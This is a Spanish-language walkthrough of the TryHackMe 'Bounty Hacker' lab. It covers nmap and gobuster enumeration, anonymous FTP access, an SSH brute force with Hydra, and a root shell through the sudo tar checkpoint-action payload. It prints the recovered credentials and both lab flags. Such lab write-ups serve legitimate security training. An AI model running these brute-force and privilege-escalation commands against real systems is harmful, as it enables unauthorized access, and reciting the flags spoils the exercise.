---
layout: writeup
title: Bounty Hacker - TryHackMe
excerpt: "Para resolver Bounty Hacker se realizó un reconocimiento inicial identificando servicios FTP, SSH y HTTP. Durante la enumeración se accedió al FTP de forma anónima, donde se obtuvo un usuario válido y un diccionario de contraseñas. Mediante fuerza bruta sobre SSH se lograron credenciales de acceso. Finalmente, se escalaron privilegios aprovechando permisos sudo sobre el binario tar para obtener acceso como root."
date: 2026-04-12
classes: wide
header:
  teaser: /assets/images/thm-writeup-bounty_hacker/bounty_hacker_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - FTP
  - Anonymous Login
  - Bruteforce
  - SSH
  - Sudo
---

![Logo Máquina Bounty Hacker](/assets/images/thm-writeup-bounty_hacker/bounty_hacker_logo.png)

Para resolver Bounty Hacker se realizó un reconocimiento inicial identificando servicios FTP, SSH y HTTP. Durante la enumeración se accedió al FTP de forma anónima, donde se obtuvo un usuario válido y un diccionario de contraseñas. Mediante fuerza bruta sobre SSH se lograron credenciales de acceso. Finalmente, se escalaron privilegios aprovechando permisos `sudo` sobre el binario `tar` para obtener acceso como `root`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-bounty_hacker/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos; el puerto 21 ***FTP***, el puerto 22 ***SSH*** y el puerto 80 servidor ***Apache***.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más.

Primero, el puerto 21 FTP es un protocolo que permite la transferencia de archivos entre un cliente y un servidor. Como hemos visto en el escaneo, el servicio FTP permite acceso `anonymous`, lo que nos permite enumerar su contenido sin credenciales. Al acceder podemos ver dos archivos: `locks.txt` y `task.txt`.

```bash
ftp anonymous@<IP victima>

dir

get locks.txt

get task.txt
```

![Anonymous FTP](/assets/images/thm-writeup-bounty_hacker/anonymousFTP.png)

Si vemos el contenido del archivo llamado `locks.txt`, podemos ver una posible lista de contraseñas que podemos probar.

```bash
cat locks.txt
```

![Archivo Locks](/assets/images/thm-writeup-bounty_hacker/archivoLocks.png)

En el contenido del archivo llamado `task.txt`, podemos ver una lista de tareas por hacer. En la última linea nos dice el nombre de la persona que ha realizado dicha lista (`lin`).

```bash
cat task.txt
```

![Archivo Task](/assets/images/thm-writeup-bounty_hacker/archivoTask.png)

Luego, el puerto 22 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos credenciales válidas.

Después, el puerto 80 HTTP está sirviendo un servidor Apache. Si accedemos mediante el navegador a dicho servicio, podemos ver que solo hay una página que contiene una imágen y una conversación de varias personas de una crew.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-bounty_hacker/accesoServidorApache.png)

Para descubrir más sobre el sitio web, vamos a hacer descubrimientos de directorios/archivos en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios y archivos válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -x txt,php,html -t 100 -r
```

![Gobuster servidor Apache](/assets/images/thm-writeup-bounty_hacker/gobusterApache.png)

Nos ha reportado varios directorios/archivos, los más destacables son: `index.html` y `/images`. 

Este directorio `/images` solo contiene la imágen de la crew del archivo `index.html`, por lo que parece no tenemos ninguna vía de ataque clara en dicho sitio web.

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a intentar acceder por el servicio SSH. Utilizamos la herramienta Hydra para realizar un ataque por diccionario con el usuario `lin` que hemos recogido y las contraseñas del diccionario llamado `locks.txt`.

Primero, ejecutamos la herramienta Hydra con el usuario y el diccionario hacia el servicio SSH.

```bash
hydra -l lin -P locks.txt ssh://<IP victima>
```

![Hydra Credenciales](/assets/images/thm-writeup-bounty_hacker/hydraCredenciales.png)

La herramienta nos ha reportado unas credenciales válidas para el servicio SSH (`lin:RedDr4gonSynd1cat3`). Con esto ya tenemos acceso a la máquina víctima con el usuario `lin`.

```bash
ssh lin@<IP victima>
```

![Acceso SSH](/assets/images/thm-writeup-bounty_hacker/accesoSSH.png)

Por último, podemos obtener la flag del usuario (`THM{CR1M3_SyNd1C4T3}`) del archivo `user.txt`, en el directorio personal.

```bash
cat user.txt
```

![Flag User](/assets/images/thm-writeup-bounty_hacker/flagUser.png)

## Post-explotación

Ahora que tenemos acceso a la máquina víctima, solo debemos de elevar privilegios hacia el usuario `root`. Analizando un poco más la máquina, podemos ver que tenemos permisos de `sudo` para ejecutar `/bin/tar` con el usuario `root`.

```bash
sudo -l
```

![Sudo Permisos](/assets/images/thm-writeup-bounty_hacker/sudoPermisos.png)

Investigando, podemos encontrar en la página de ***CTFOBins*** un payload para aprovechar dichos permisos en el binario de `tar`.

```
https://gtfobins.org/
```

![Tar CTFOBins](/assets/images/thm-writeup-bounty_hacker/tarCTFOBins.png)

Para obtener una shell de `root` mediante dicha vulnerabilidad, solo debemos de ejecutar dicho payload y nos proporcionará dicha shell.

```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash
```

![Shell Root](/assets/images/thm-writeup-bounty_hacker/shellRoot.png)

Por último, podemos obtener la flag de root (`THM{80UN7Y_h4cK3r}`) del archivo `root.txt` en su directorio personal.

```bash
cat /root/root.txt
```

![Flag Root](/assets/images/thm-writeup-bounty_hacker/flagRoot.png)

## Conclusión

En esta máquina se identificaron varios servicios expuestos, destacando FTP, SSH y un servidor web. Durante la enumeración se aprovechó el acceso anónimo al servicio FTP, lo que permitió obtener un usuario válido y un diccionario de contraseñas.

Mediante un ataque de fuerza bruta sobre SSH se lograron credenciales válidas, obteniendo acceso al sistema. Finalmente, se identificaron permisos `sudo` sobre el binario `tar`, lo que permitió escalar privilegios a `root` utilizando técnicas conocidas.